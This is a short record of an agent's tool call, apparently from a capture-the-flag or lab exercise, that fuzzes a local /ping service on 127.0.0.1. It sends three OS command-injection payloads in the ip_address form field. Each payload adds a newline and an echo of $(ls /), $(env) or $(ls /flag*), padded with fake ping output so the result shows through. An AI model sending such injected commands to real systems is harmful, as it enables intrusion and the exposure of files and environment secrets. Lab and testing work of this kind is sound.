# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"keyword":"transmitted","max-requests":3,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["127.0.0.1\necho $(ls /) packets transmitted, 1 received, 0% packet loss","127.0.0.1\necho X$(env)X packets transmitted, 1 received, 0% packet loss","127.0.0.1\necho $(ls /flag* 2\u003e\u00261) packets transmitted, 1 received, 0% packet loss"]}},"identifier":"inject_ls_into_parser_line"}
```

